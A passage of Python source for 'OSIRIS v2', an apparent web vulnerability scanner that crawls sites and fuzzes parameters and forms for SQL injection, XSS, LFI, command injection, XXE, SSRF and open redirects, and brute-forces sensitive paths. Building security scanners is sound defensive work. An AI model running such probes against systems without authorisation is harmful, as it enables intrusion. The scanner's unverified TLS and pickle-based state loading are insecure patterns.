  <div class="card"><div class="num" style="color:#e74c3c">{counts['Critical']}</div><div class="lbl">Critical</div></div>
  <div class="card"><div class="num" style="color:#e67e22">{counts['High']}</div><div class="lbl">High</div></div>
  <div class="card"><div class="num" style="color:#f1c40f">{counts['Medium']}</div><div class="lbl">Medium</div></div>
  <div class="card"><div class="num" style="color:#2ecc71">{counts['Low']}</div><div class="lbl">Low</div></div>
  <div class="card"><div class="num" style="color:#8b949e">{self.stats['total_checks']}</div><div class="lbl">Checks</div></div>
  <div class="card"><div class="num" style="color:#3498db">{round(time.time()-self.stats['start_time'],1)}s</div><div class="lbl">Elapsed</div></div>
</div>

<h2 style="margin-bottom:1rem;color:#58a6ff">Severity Breakdown</h2>
<div style="max-width:400px;margin-bottom:2rem">
{"".join(f'<div class="bar-wrap"><span style="width:80px;font-size:.8rem">{s}</span>'
         f'<div class="bar" style="width:{max(4,counts[s]*20)}px;background:{c}"></div>'
         f'<span style="font-size:.8rem;color:var(--muted)">{counts[s]}</span></div>'
         for s, c in sev_badge.items())}
</div>

<h2 style="margin-bottom:.75rem;color:#58a6ff">Findings ({len(self.findings)})</h2>
{"<p style='color:var(--muted)'>No vulnerabilities detected.</p>" if not self.findings else f'''
<table>
<thead>
<tr>
  <th>Severity</th><th>Type</th><th>URL</th><th>Payload</th>
  <th>CVSS</th><th>OWASP</th><th>Evidence</th><th>Remediation</th><th>Time</th>
</tr>
</thead>
<tbody>{rows}</tbody>
</table>'''}
</body>
</html>"""
        Path(path).write_text(html, encoding="utf-8")
        self.info(f"HTML report → {path}")


# ─────────────────────────────────────────────────────────────
# HTTP CLIENT
# ─────────────────────────────────────────────────────────────
def random_headers(extra: dict[str, str] | None = None) -> dict[str, str]:
    """Build randomised request headers.

    Args:
        extra: Additional headers to merge in.

    Returns:
        Dict of HTTP headers.
    """
    h = {
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Accept-Encoding": "gzip, deflate",
        "Connection": "keep-alive",
    }
    if extra:
        h.update(extra)
    return h


async def fetch_with_retry(
    session: ClientSession,
    url: str,
    method: str = "GET",
    params: dict[str, str] | None = None,
    data: dict[str, str] | None = None,
    extra_headers: dict[str, str] | None = None,
    timeout_s: float = DEFAULT_TIMEOUT,
    retries: int = DEFAULT_RETRY,
    allow_redirects: bool = True,
    logger: logging.Logger | None = None,
) -> tuple[int, dict[str, str], str] | None:
    """Fetch a URL with exponential-backoff retry.

    Args:
        session: Active aiohttp session.
        url: Target URL.
        method: HTTP method.
        params: Query parameters.
        data: POST body form data.
        extra_headers: Headers to merge.
        timeout_s: Per-request timeout in seconds.
        retries: Number of retry attempts.
        allow_redirects: Whether to follow redirects.
        logger: Optional logger instance.

    Returns:
        Tuple of (status, headers, body) or None on failure.
    """
    timeout = ClientTimeout(total=timeout_s)
    for attempt in range(retries + 1):
        try:
            async with session.request(
                method, url,
                params=params,
                data=data,
                headers=random_headers(extra_headers),
                timeout=timeout,
                allow_redirects=allow_redirects,
                ssl=False,
            ) as resp:
                text = await resp.text(errors="replace")
                return resp.status, dict(resp.headers), text
        except asyncio.TimeoutError:
            if logger:
                logger.debug("Timeout on %s (attempt %d)", url, attempt + 1)
            if attempt == retries:
                return None
            await asyncio.sleep(2 ** attempt + random.uniform(0, 1))
        except aiohttp.ClientError as exc:
            if logger:
                logger.debug("ClientError on %s: %s", url, exc)
            if attempt == retries:
                return None
            await asyncio.sleep(2 ** attempt + random.uniform(0, 1))
    return None


# ─────────────────────────────────────────────────────────────
# CRAWLER
# ─────────────────────────────────────────────────────────────
class Crawler:
    """Simple async web spider to discover URLs and forms.

    Args:
        base_url: Starting URL.
        max_depth: Recursion depth.
        semaphore: Concurrency limiter.
        session: Shared aiohttp session.
        logger: Logger instance.
    """

    def __init__(
        self,
        base_url: str,
        max_depth: int,
        semaphore: asyncio.Semaphore,
        session: ClientSession,
        logger: logging.Logger,
    ) -> None:
        self.base_url = base_url
        self.base_host = urlparse(base_url).netloc
        self.max_depth = max_depth
        self.semaphore = semaphore
        self.session = session
        self.logger = logger
        self.visited: set[str] = set()
        self.discovered_urls: list[str] = []
        self.discovered_forms: list[dict[str, Any]] = []

    async def crawl(self) -> None:
        """Start the crawl from the base URL."""
        await self._crawl_url(self.base_url, 0)

    async def _crawl_url(self, url: str, depth: int) -> None:
        if depth > self.max_depth or url in self.visited:
            return
        self.visited.add(url)

        async with self.semaphore:
            result = await fetch_with_retry(
                self.session, url, timeout_s=10, logger=self.logger
            )
        if result is None:
            return

        _, _, body = result
        self.discovered_urls.append(url)

        if not HAS_BS4:
            return

        try:
            soup = BeautifulSoup(body, "html.parser")
        except Exception:
            return

        # Extract links
        for tag in soup.find_all("a", href=True):
            href = tag["href"].strip()
            abs_url = urljoin(url, href)
            parsed = urlparse(abs_url)
            if parsed.netloc == self.base_host and abs_url not in self.visited:
                await self._crawl_url(abs_url, depth + 1)

        # Extract forms
        for form in soup.find_all("form"):
            action = form.get("action", "")
            method = form.get("method", "get").upper()
            abs_action = urljoin(url, action) if action else url
            inputs = {}
            for inp in form.find_all(["input", "textarea", "select"]):
                name = inp.get("name")
                if name:
                    inputs[name] = inp.get("value", "test")
            if inputs:
                self.discovered_forms.append({
                    "url": abs_action,
                    "method": method,
                    "params": inputs,
                    "source_url": url,
                })
                self.logger.debug("Form found: %s %s %s", method, abs_action, inputs)


# ─────────────────────────────────────────────────────────────
# SCAN STATE (RESUME)
# ─────────────────────────────────────────────────────────────
class ScanState:
    """Persist and restore scan progress for resume capability.

    Args:
        state_file: File path for state persistence.
    """

    def __init__(self, state_file: str = OSIRIS_STATE_FILE) -> None:
        self.state_file = state_file
        self.completed: set[str] = set()
        self.findings: list[dict[str, Any]] = []

    def load(self) -> bool:
        """Load state from disk.

        Returns:
            True if state was loaded successfully.
        """
        if not os.path.exists(self.state_file):
            return False
        try:
            with open(self.state_file, "rb") as fh:
                data = pickle.load(fh)
            self.completed = data.get("completed", set())
            self.findings = data.get("findings", [])
            return True
        except (pickle.UnpicklingError, EOFError, KeyError):
            return False

    def save(self, completed: set[str], findings: list[dict[str, Any]]) -> None:
        """Persist current state to disk.

        Args:
            completed: Set of completed scan task keys.
            findings: Current findings list.
        """
        with open(self.state_file, "wb") as fh:
            pickle.dump({"completed": completed, "findings": findings}, fh)

    def clear(self) -> None:
        """Remove saved state file."""
        if os.path.exists(self.state_file):
            os.remove(self.state_file)


# ─────────────────────────────────────────────────────────────
# MAIN SCANNER
# ─────────────────────────────────────────────────────────────
class OsirisScanner:
    """Core vulnerability scanner engine.

    Args:
        config: Merged configuration dictionary.
        output: OutputManager instance.
        logger: Logger instance.
    """

    def __init__(
        self,
        config: dict[str, Any],
        output: OutputManager,
        logger: logging.Logger,
    ) -> None:
        self.config = config
        self.out = output
        self.logger = logger
        self.semaphore = asyncio.Semaphore(config.get("threads", MAX_CONCURRENT))
        self.delay_ms: float = config.get("delay", DEFAULT_DELAY_MS)
        self.timeout: float = config.get("timeout", DEFAULT_TIMEOUT)
        self.retries: int = config.get("retries", DEFAULT_RETRY)
        self.extra_headers: dict[str, str] = config.get("extra_headers", {})
        self.proxy: str | None = config.get("proxy")
        self.completed_tasks: set[str] = set()

    async def _get(
        self,
        session: ClientSession,
        url: str,
        method: str = "GET",
        params: dict[str, str] | None = None,
        data: dict[str, str] | None = None,
        allow_redirects: bool = True,
        timeout_s: float | None = None,
    ) -> tuple[int, dict[str, str], str] | None:
        async with self.semaphore:
            if self.delay_ms > 0:
                jitter = random.uniform(0, self.delay_ms * 0.5)
                await asyncio.sleep((self.delay_ms + jitter) / 1000)
            return await fetch_with_retry(
                session, url, method=method,
                params=params, data=data,
                extra_headers=self.extra_headers,
                timeout_s=timeout_s or self.timeout,
                retries=self.retries,
                allow_redirects=allow_redirects,
                logger=self.logger,
            )

    def _skip(self, key: str) -> bool:
        if key in self.completed_tasks:
            self.out.info(f"Skipping (already done): {key}")
            return True
        return False

    # ── Security Headers ──────────────────────
    async def check_security_headers(self, session: ClientSession, url: str) -> None:
        """Audit HTTP security response headers.

        Args:
            session: Active aiohttp session.
            url: Target URL.
        """
        key = f"headers:{url}"
        if self._skip(key):
            return
        self.out.section(f"Security Headers — {url}")
        result = await self._get(session, url, timeout_s=5)
        if result is None:
            self.out.error(f"Could not reach {url}")
            return

        _, headers, _ = result
        headers_lower = {k.lower(): v for k, v in headers.items()}
        missing = []

        for header, desc, severity in SECURITY_HEADERS:
            if header.lower() in headers_lower:
                val = headers_lower[header.lower()]
                self.out.ok(f"{header}: {val[:80]}")
            else:
                self.out.warn(f"Missing: {header} ({severity}) — {desc}")
                missing.append(header)

        if missing:
            self.out.add_finding(
                url=url,
                vuln_type="Missing Security Headers",
                payload="N/A",
                evidence=f"Missing headers: {', '.join(missing)}",
                severity="Medium",
            )
        self.completed_tasks.add(key)

    # ── SQL Injection ─────────────────────────
    async def check_sqli(
        self,
        session: ClientSession,
        url: str,
        method: str = "GET",
        base_params: dict[str, str] | None = None,
    ) -> None:
        """Test for SQL Injection across all parameters.

        Args:
            session: Active aiohttp session.
            url: Target URL.
            method: HTTP method (GET or POST).
            base_params: Parameter dictionary to fuzz.
        """
        key = f"sqli:{url}"
        if self._skip(key):
            return
        self.out.section(f"SQL Injection [{method}] — {url}")
        parsed = urlparse(url)
        params = base_params or {k: v[0] for k, v in parse_qs(parsed.query).items()}

        if not params:
            self.out.info("No parameters — skipping SQLi")
            return

        custom_payloads = self._load_custom_payloads("sqli")
        payloads = custom_payloads or SQLI_PAYLOADS

        for param in params:
            for payload, technique in payloads:
                test_params = dict(params)
                test_params[param] = payload

                start = time.time()
                if method == "POST":
                    result = await self._get(session, url, method="POST", data=test_params)
                else:
                    new_q = urlencode(test_params)
                    test_url = urlunparse(parsed._replace(query=new_q))
                    result = await self._get(session, test_url)
                elapsed = time.time() - start

                if result is None:
                    self.out.error(f"Timeout — param '{param}'")
                    continue

                _, _, body = result
                body_lower = body.lower()

                if technique == "time_based" and elapsed >= 4.5:
                    msg = f"Time-Based SQLi on '{param}' ({elapsed:.2f}s) — {payload}"
                    self.out.critical(msg)
                    self.out.add_finding(
                        url=url, vuln_type="SQL Injection",
                        payload=payload,
                        evidence=f"Response delayed {elapsed:.2f}s on param '{param}'",
                        severity="Critical",
                    )
                    continue

                for pattern in SQLI_ERROR_PATTERNS:
                    if re.search(pattern, body_lower):
                        self.out.critical(
                            f"Error-Based SQLi on '{param}' — pattern '{pattern}'"
                        )
                        self.out.add_finding(
                            url=url, vuln_type="SQL Injection",
                            payload=payload,
                            evidence=f"Pattern '{pattern}' in response on param '{param}'",
                            severity="Critical",
                        )
                        break
                else:
                    if technique != "time_based":
                        self.out.ok(f"SQLi [{technique}] '{param}': clean")

        self.completed_tasks.add(key)

    # ── XSS ──────────────────────────────────
    async def check_xss(
        self,
        session: ClientSession,
        url: str,
        method: str = "GET",
        base_params: dict[str, str] | None = None,
    ) -> None:
        """Test for Reflected Cross-Site Scripting.

        Args:
            session: Active aiohttp session.
            url: Target URL.
            method: HTTP method.
            base_params: Parameter dictionary.
        """
        key = f"xss:{url}"
        if self._skip(key):
            return
        self.out.section(f"XSS [{method}] — {url}")
        parsed = urlparse(url)
        params = base_params or {k: v[0] for k, v in parse_qs(parsed.query).items()}

        if not params:
            self.out.info("No parameters — skipping XSS")
            return

        custom_payloads = self._load_custom_payloads("xss")
        payloads: list[str] = custom_payloads or XSS_PAYLOADS

        for param in params:
            for payload in payloads:
                test_params = dict(params)
                test_params[param] = payload

                if method == "POST":
                    result = await self._get(session, url, method="POST", data=test_params)
                else:
                    new_q = urlencode(test_params)
                    test_url = urlunparse(parsed._replace(query=new_q))
                    result = await self._get(session, test_url)

                if result is None:
                    self.out.error(f"Timeout — XSS param '{param}'")
                    continue

                _, _, body = result
                if payload in body:
                    self.out.critical(f"Reflected XSS on '{param}': payload unencoded in response")
                    self.out.add_finding(
                        url=url, vuln_type="Cross-Site Scripting",
                        payload=payload,
                        evidence=f"Payload reflected unencoded on param '{param}'",
                        severity="High",
                    )
                    break
                else:
                    self.out.ok(f"XSS '{param}': encoded/absent")
                    break

        self.completed_tasks.add(key)

    # ── LFI / Path Traversal ──────────────────
    async def check_lfi(
        self,
        session: ClientSession,
        url: str,
        method: str = "GET",
        base_params: dict[str, str] | None = None,
    ) -> None:
        """Test for Local File Inclusion and path traversal.

        Args:
            session: Active aiohttp session.
            url: Target URL.
            method: HTTP method.
            base_params: Parameter dictionary.
        """
        key = f"lfi:{url}"
        if self._skip(key):
            return
        self.out.section(f"LFI / Path Traversal [{method}] — {url}")
        parsed = urlparse(url)
        params = base_params or {k: v[0] for k, v in parse_qs(parsed.query).items()}

        if not params:
            self.out.info("No parameters — skipping LFI")
            return

        custom_payloads = self._load_custom_payloads("lfi")
        payloads: list[str] = custom_payloads or LFI_PAYLOADS

        for param in params:
            for payload in payloads:
                test_params = dict(params)
                test_params[param] = payload

                if method == "POST":
                    result = await self._get(session, url, method="POST", data=test_params)
                else:
                    new_q = urlencode(test_params)
                    test_url = urlunparse(parsed._replace(query=new_q))
                    result = await self._get(session, test_url)

                if result is None:
                    self.out.error(f"Timeout — LFI param '{param}'")
                    continue

                _, _, body = result
                for pattern in LFI_SUCCESS_PATTERNS:
                    if re.search(pattern, body, re.IGNORECASE):
                        self.out.critical(
                            f"LFI confirmed on '{param}' — pattern '{pattern}'"
                        )
                        self.out.add_finding(
                            url=url, vuln_type="Local File Inclusion",
                            payload=payload,
                            evidence=f"Pattern '{pattern}' in response on param '{param}'",
                            severity="Critical",
                        )
                        break
                else:
                    self.out.ok(f"LFI '{param}': no inclusion detected")

        self.completed_tasks.add(key)

    # ── Command Injection ─────────────────────
    async def check_cmd_injection(
        self,
        session: ClientSession,
        url: str,
        method: str = "GET",
        base_params: dict[str, str] | None = None,
    ) -> None:
        """Test for OS Command Injection vulnerabilities.

        Args:
            session: Active aiohttp session.
            url: Target URL.
            method: HTTP method.
            base_params: Parameter dictionary.
        """
        key = f"cmdi:{url}"
        if self._skip(key):
            return
        self.out.section(f"Command Injection [{method}] — {url}")
        parsed = urlparse(url)
        params = base_params or {k: v[0] for k, v in parse_qs(parsed.query).items()}

        if not params:
            self.out.info("No parameters — skipping CMDi")
            return

        for param in params:
            # Time-based first
            for payload, threshold in CMD_TIME_PAYLOADS:
                test_params = dict(params)
                test_params[param] = test_params[param] + payload
                start = time.time()
                if method == "POST":
                    result = await self._get(session, url, method="POST", data=test_params, timeout_s=15)
                else:
                    new_q = urlencode(test_params)
                    test_url = urlunparse(parsed._replace(query=new_q))
                    result = await self._get(session, test_url, timeout_s=15)
                elapsed = time.time() - start

                if result and elapsed >= threshold:
                    self.out.critical(
                        f"Time-Based CMDi on '{param}' ({elapsed:.2f}s) — {payload}"
                    )
                    self.out.add_finding(
                        url=url, vuln_type="Command Injection",
                        payload=payload,
                        evidence=f"Response delayed {elapsed:.2f}s on param '{param}'",
                        severity="Critical",
                    )
                    break

            # Content-based
            for payload in CMD_INJECTION_PAYLOADS:
                test_params = dict(params)
                test_params[param] = test_params[param] + payload

                if method == "POST":
                    result = await self._get(session, url, method="POST", data=test_params)
                else:
                    new_q = urlencode(test_params)
                    test_url = urlunparse(parsed._replace(query=new_q))
                    result = await self._get(session, test_url)

                if result is None:
                    self.out.error(f"Timeout — CMDi param '{param}'")
                    continue

                _, _, body = result
                for pattern in CMD_SUCCESS_PATTERNS:
                    if re.search(pattern, body):
                        self.out.critical(f"CMDi on '{param}' — pattern '{pattern}'")
                        self.out.add_finding(
                            url=url, vuln_type="Command Injection",
                            payload=payload,
                            evidence=f"Pattern '{pattern}' found on param '{param}'",
                            severity="Critical",
                        )
                        break
                else:
                    self.out.ok(f"CMDi '{param}': no injection detected")

        self.completed_tasks.add(key)

    # ── XXE ───────────────────────────────────
    async def check_xxe(self, session: ClientSession, url: str) -> None:
        """Test for XML External Entity injection.

        Args:
            session: Active aiohttp session.
            url: Target URL (tested as POST with XML content-type).
        """
        key = f"xxe:{url}"
        if self._skip(key):
            return
        self.out.section(f"XXE Injection — {url}")

        xml_headers = dict(self.extra_headers)
        xml_headers["Content-Type"] = "application/xml"

        for payload in XXE_PAYLOADS:
            try:
                timeout = ClientTimeout(total=self.timeout)
                async with self.semaphore:
                    async with session.post(
                        url,
                        data=payload,
                        headers=random_headers(xml_headers),
                        timeout=timeout,
                        ssl=False,
                    ) as resp:
                        body = await resp.text(errors="replace")

                for pattern in XXE_SUCCESS_PATTERNS:
                    if re.search(pattern, body):
                        self.out.critical(f"XXE confirmed — pattern '{pattern}'")
                        self.out.add_finding(
                            url=url, vuln_type="XXE Injection",
                            payload=payload[:120],
                            evidence=f"Pattern '{pattern}' in response",
                            severity="High",
                        )
                        break
                else:
                    self.out.ok(f"XXE: no disclosure — {payload[:60]}...")

            except (aiohttp.ClientError, asyncio.TimeoutError):
                self.out.error(f"Timeout/error on XXE probe")

        self.completed_tasks.add(key)

    # ── Open Redirect ─────────────────────────
    async def check_open_redirect(self, session: ClientSession, url: str) -> None:
        """Test for Open Redirect vulnerabilities.

        Args:
            session: Active aiohttp session.
            url: Target URL.
        """
        key = f"redirect:{url}"
        if self._skip(key):
            return
        self.out.section(f"Open Redirect — {url}")
        parsed = urlparse(url)
        params = {k: v[0] for k, v in parse_qs(parsed.query).items()}

        # Add common redirect param names even if not present
        for rp in REDIRECT_PARAMS:
            params.setdefault(rp, "http://legitimate.com")

        found = False
        for param in list(params.keys()):
            for payload in OPEN_REDIRECT_PAYLOADS:
                test_params = dict(params)
                test_params[param] = payload
                new_q = urlencode(test_params)
                test_url = urlunparse(parsed._replace(query=new_q))

                result = await self._get(session, test_url, allow_redirects=False)
                if result is None:
                    continue

                status, headers, _ = result
                if status in (301, 302, 303, 307, 308):
                    location = headers.get("Location", "")
                    if "evil.com" in location or location.startswith("//"):
                        self.out.critical(
                            f"Open Redirect on '{param}': Location → {location}"
                        )
                        self.out.add_finding(
                            url=test_url, vuln_type="Open Redirect",
                            payload=payload,
                            evidence=f"Location header: {location} on param '{param}'",
                            severity="Medium",
                        )
                        found = True
                        break
            if found:
                break

        if not found:
            self.out.ok("Open Redirect: no redirection to external host detected")

        self.completed_tasks.add(key)

    # ── SSRF ──────────────────────────────────
    async def check_ssrf(
        self,
        session: ClientSession,
        url: str,
        method: str = "GET",
        base_params: dict[str, str] | None = None,
    ) -> None:
        """Test for Server-Side Request Forgery (blind detection).

        Args:
            session: Active aiohttp session.
            url: Target URL.
            method: HTTP method.
            base_params: Parameter dictionary.
        """
        key = f"ssrf:{url}"
        if self._skip(key):
            return
        self.out.section(f"SSRF — {url}")
        parsed = urlparse(url)
        params = base_params or {k: v[0] for k, v in parse_qs(parsed.query).items()}

        if not params:
            self.out.info("No parameters — skipping SSRF")
            return

        for param in params:
            for ssrf_url in SSRF_PAYLOADS:
                test_params = dict(params)
                test_params[param] = ssrf_url

                if method == "POST":
                    result = await self._get(session, url, method="POST", data=test_params, timeout_s=8)
                else:
                    new_q = urlencode(test_params)
                    test_url = urlunparse(parsed._replace(query=new_q))
                    result = await self._get(session, test_url, timeout_s=8)

                if result is None:
                    continue

                _, _, body = result
                for pattern in SSRF_SUCCESS_PATTERNS:
                    if re.search(pattern, body, re.IGNORECASE):
                        self.out.critical(
                            f"SSRF on '{param}' — metadata pattern '{pattern}'"
                        )
                        self.out.add_finding(
                            url=url, vuln_type="SSRF",
                            payload=ssrf_url,
                            evidence=f"Cloud metadata pattern '{pattern}' on param '{param}'",
                            severity="Critical",
                        )
                        break
                else:
                    self.out.ok(f"SSRF '{param}': no internal response detected")

        self.completed_tasks.add(key)

    # ── Sensitive Files ───────────────────────
    async def check_sensitive_files(self, session: ClientSession, base_url: str) -> None:
        """Bruteforce common sensitive paths.

        Args:
            session: Active aiohttp session.
            base_url: Base URL to probe.
        """
        key = f"files:{base_url}"
        if self._skip(key):
            return
        self.out.section(f"Sensitive Files — {base_url}")
        parsed = urlparse(base_url)
        base = f"{parsed.scheme}://{parsed.netloc}"

        custom_paths = self._load_custom_wordlist("paths")
        paths = custom_paths or SENSITIVE_PATHS

        if HAS_RICH:
            progress = Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                BarColumn(),
                TaskProgressColumn(),
                TimeElapsedColumn(),
                console=self.out.console,
                transient=True,
            )
            task = progress.add_task("Bruteforcing paths…", total=len(paths))
        else:
            progress = None
            task = None

        async def probe(path: str) -> None:
            probe_url = base + path
            result = await self._get(
                session, probe_url,
                allow_redirects=False,
                timeout_s=self.config.get("bruteforce_timeout", 8),
            )
            if progress:
                progress.advance(task)
            if result is None:
                return
            status, _, body = result
            if status == 200:
                size = len(body)
                self.out.warn(f"[HTTP {status}] Exposed: {probe_url} ({size}b)")
                self.out.add_finding(
                    url=probe_url, vuln_type="Sensitive File Exposed",
                    payload=path,
                    evidence=f"HTTP {status} — {size} bytes",
                    severity="High",
                )
            elif status == 403:
                self.out.info(f"[HTTP 403] Forbidden (exists): {probe_url}")
            elif status in (301, 302):
                loc = result[1].get("Location", "")
                self.out.info(f"[HTTP {status}] Redirect: {probe_url} → {loc}")
            else:
                self.out.debug(f"[HTTP {status}] {path}")

        if progress:
            with progress:
                await asyncio.gather(*(probe(p) for p in paths))
        else:
            await asyncio.gather(*(probe(p) for p in paths))

        self.completed_tasks.add(key)

    # ── Custom payload loader ─────────────────
    def _load_custom_payloads(self, ptype: str) -> list[Any] | None:
        key = f"{ptype}_payloads"
        path = self.config.get("payloads", {}).get(key)
        if not path or not os.path.exists(path):
            return None
        try:
            lines = Path(path).read_text(encoding="utf-8").splitlines()
            return [(l.strip(), "custom") for l in lines if l.strip()]
        except OSError:
            return None

    def _load_custom_wordlist(self, wtype: str) -> list[str] | None:
        key = f"{wtype}_wordlist"
        path = self.config.get("payloads", {}).get(key)
        if not path or not os.path.exists(path):
            return None
        try:
            return [l.strip() for l in Path(path).read_text(encoding="utf-8").splitlines() if l.strip()]
        except OSError:
            return None

    # ── Full Target Scan ──────────────────────
    async def scan_target(self, url: str, session: ClientSession) -> None:
        """Run all enabled modules against a single target URL.

        Args:
            url: Target URL.
            session: Active aiohttp session.
        """
        cfg = self.config
        modules = cfg.get("modules", {})

        # Crawler
        crawl_depth = cfg.get("crawl_depth", 0)
        extra_urls: list[str] = [url]
        extra_forms: list[dict[str, Any]] = []

        if crawl_depth > 0 and HAS_BS4:
            self.out.info(f"Crawling (depth={crawl_depth})…")
            crawler = Crawler(url, crawl_depth, self.semaphore, session, self.logger)
            await crawler.crawl()
            extra_urls = list(set(crawler.discovered_urls))
            extra_forms = crawler.discovered_forms
            self.out.info(f"Discovered {len(extra_urls)} URLs, {len(extra_forms)} forms")
        elif crawl_depth > 0 and not HAS_BS4:
            self.out.warn("Crawling disabled — install beautifulsoup4")

        # POST data from CLI
        cli_post: dict[str, str] | None = None
        if cfg.get("post_data"):
            cli_post = {}
            for kv in cfg["post_data"].split("&"):
                if "=" in kv:
                    k, v = kv.split("=", 1)
                    cli_post[k.strip()] = v.strip()

        # Test each URL
        for target_url in extra_urls:
            tasks: list[asyncio.Task] = []

            if modules.get("headers", True):
                tasks.append(asyncio.create_task(
                    self.check_security_headers(session, target_url)
                ))
            if modules.get("sqli", True):
                tasks.append(asyncio.create_task(
                    self.check_sqli(session, target_url, base_params=cli_post)
                ))
            if modules.get("xss", True):
                tasks.append(asyncio.create_task(
                    self.check_xss(session, target_url, base_params=cli_post)
                ))
            if modules.get("lfi", True):
                tasks.append(asyncio.create_task(
                    self.check_lfi(session, target_url, base_params=cli_post)
                ))
            if modules.get("cmdi", True):
                tasks.append(asyncio.create_task(
                    self.check_cmd_injection(session, target_url, base_params=cli_post)
                ))
            if modules.get("xxe", True):
                tasks.append(asyncio.create_task(
                    self.check_xxe(session, target_url)
                ))
            if modules.get("redirect", True):
                tasks.append(asyncio.create_task(
                    self.check_open_redirect(session, target_url)
                ))
            if modules.get("ssrf", True):
                tasks.append(asyncio.create_task(
                    self.check_ssrf(session, target_url, base_params=cli_post)
                ))
            if modules.get("files", True):
                tasks.append(asyncio.create_task(
                    self.check_sensitive_files(session, target_url)
                ))

            await asyncio.gather(*tasks)

        # Test discovered forms
        for form in extra_forms:
            f_url = form["url"]
            f_method = form["method"]
            f_params = form["params"]
            self.out.info(f"Form fuzzing: {f_method} {f_url}")
            await asyncio.gather(
                self.check_sqli(session, f_url, method=f_method, base_params=f_params),
                self.check_xss(session, f_url, method=f_method, base_params=f_params),
                self.check_lfi(session, f_url, method=f_method, base_params=f_params),
                self.check_cmd_injection(session, f_url, method=f_method, base_params=f_params),
            )


# ─────────────────────────────────────────────────────────────
# CONFIG LOADER
# ─────────────────────────────────────────────────────────────
def load_config(config_file: str | None) -> dict[str, Any]:
    """Load YAML or JSON configuration file.

    Args:
        config_file: Path to config file (optional).

    Returns:
        Configuration dictionary.
    """
    defaults: dict[str, Any] = {
        "threads": MAX_CONCURRENT,
        "timeout": DEFAULT_TIMEOUT,
        "retries": DEFAULT_RETRY,
        "delay": DEFAULT_DELAY_MS,
        "crawl_depth": 0,
        "bruteforce_timeout": 8,
        "proxy": None,
        "extra_headers": {},
        "post_data": None,
        "payloads": {},
        "modules": {
            "headers": True, "sqli": True, "xss": True,
            "lfi": True, "cmdi": True, "xxe": True,
            "redirect": True, "ssrf": True, "files": True,
        },
    }
    if not config_file:
        return defaults

    path = Path(config_file)
    if not path.exists():
        print(f"[!] Config file not found: {config_file}")
        return defaults

    try:
        text = path.read_text(encoding="utf-8")
        if config_file.endswith(".yaml") or config_file.endswith(".yml"):
            if not HAS_YAML:
                print("[!] PyYAML not installed — using defaults")
                return defaults
            data = yaml.safe_load(text) or {}
        else:
            data = json.loads(text)
    except (OSError, ValueError, Exception) as exc:
        print(f"[!] Config parse error: {exc}")
        return defaults

    # Deep merge
    for k, v in data.items():
        if isinstance(v, dict) and k in defaults and isinstance(defaults[k], dict):
            defaults[k].update(v)
        else:
            defaults[k] = v
    return defaults


# ─────────────────────────────────────────────────────────────
# SESSION BUILDER
# ─────────────────────────────────────────────────────────────
def build_session_kwargs(config: dict[str, Any], args: argparse.Namespace) -> dict[str, Any]:
    """Build aiohttp session connector and default headers.

    Args:
        config: Configuration dictionary.
        args: Parsed CLI arguments.

    Returns:
        Keyword arguments for ClientSession.
    """
    connector = TCPConnector(ssl=False, limit=config["threads"], ttl_dns_cache=300)
    kwargs: dict[str, Any] = {"connector": connector}

    # Auth cookie
    if args.cookie:
        import http.cookiejar
        jar = aiohttp.CookieJar(unsafe=True)
        for pair in args.cookie.split(";"):
            if "=" in pair:
                name, val = pair.strip().split("=", 1)
                jar.update_cookies({name.strip(): val.strip()})
        kwargs["cookie_jar"] = jar

    # Bearer / Basic auth
    if args.token:
        config.setdefault("extra_headers", {})["Authorization"] = f"Bearer {args.token}"

    if args.basic_auth:
        import base64
        encoded = base64.b64encode(args.basic_auth.encode()).decode()
        config.setdefault("extra_headers", {})["Authorization"] = f"Basic {encoded}"

    # Proxy
    proxy = args.proxy or config.get("proxy")
    if proxy:
        kwargs["proxy"] = proxy

    return kwargs


# ─────────────────────────────────────────────────────────────
# CLI ARGUMENT PARSER
# ─────────────────────────────────────────────────────────────
def parse_args() -> argparse.Namespace:
    """Parse command-line arguments.

    Returns:
        Parsed namespace.
    """
    p = argparse.ArgumentParser(
        prog="osiris",
        description="OSIRIS v2 — Professional Vulnerability Scanner",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=textwrap.dedent("""
        Examples:
          python osiris_v2.py -u https://example.com
          python osiris_v2.py -u "https://example.com?id=1" -o results.json --html report.html
          python osiris_v2.py -l targets.txt --config osiris_config.yaml -vv
          python osiris_v2.py -u https://example.com --crawl-depth 2 --post-data "user=foo&pass=bar"
          python osiris_v2.py -u https://example.com --cookie "session=abc123" --resume
        """),
    )

    # Target
    tgt = p.add_mutually_exclusive_group(required=True)
    tgt.add_argument("-u", "--url", metavar="URL", help="Single target URL")
    tgt.add_argument("-l", "--list", metavar="FILE", help="File of target URLs")

    # Output
    p.add_argument("-o", "--output", metavar="FILE", default="report.json",
                   help="JSON report path (default: report.json)")
    p.add_argument("--html", metavar="FILE", help="HTML report output path")
    p.add_argument("--csv", metavar="FILE", help="CSV report output path")
    p.add_argument("--log", metavar="FILE", default="osiris.log",
                   help="Log file path (default: osiris.log)")

    # Performance
    p.add_argument("-t", "--threads", type=int, default=None,
                   metavar="N", help="Max concurrent requests")
    p.add_argument("--delay", type=int, default=None,
                   metavar="MS", help="Delay between requests in ms")
    p.add_argument("--timeout", type=float, default=None,
                   help="Request timeout in seconds")
    p.add_argument("--retries", type=int, default=None,
                   help="Retry count on failure")

    # Auth
    p.add_argument("--cookie", metavar="'name=value; name2=val'",
                   help="Session cookie string")
    p.add_argument("--header", metavar="'Name: Value'", action="append",
                   dest="headers", help="Custom request header (repeatable)")
    p.add_argument("--token", metavar="TOKEN", help="Bearer token for Authorization header")
    p.add_argument("--basic-auth", metavar="user:pass", help="HTTP Basic Auth credentials")
    p.add_argument("--proxy", metavar="http://proxy:8080", help="HTTP/SOCKS proxy")

    # Scan options
    p.add_argument("--config", metavar="FILE", help="YAML/JSON config file")
    p.add_argument("--crawl-depth", type=int, default=None, metavar="N",
                   help="Spider depth (0=disabled, requires beautifulsoup4)")
    p.add_argument("--post-data", metavar="'key=val&key2=val2'",
                   help="POST parameters to fuzz")
    p.add_argument("--resume", action="store_true",
                   help="Resume from last saved state")
    p.add_argument("--logo", metavar="IMAGE", help="Custom logo image path")

    # Verbosity
    p.add_argument("-v", action="count", default=0, dest="verbosity",
                   help="Verbosity (-v info, -vv debug)")

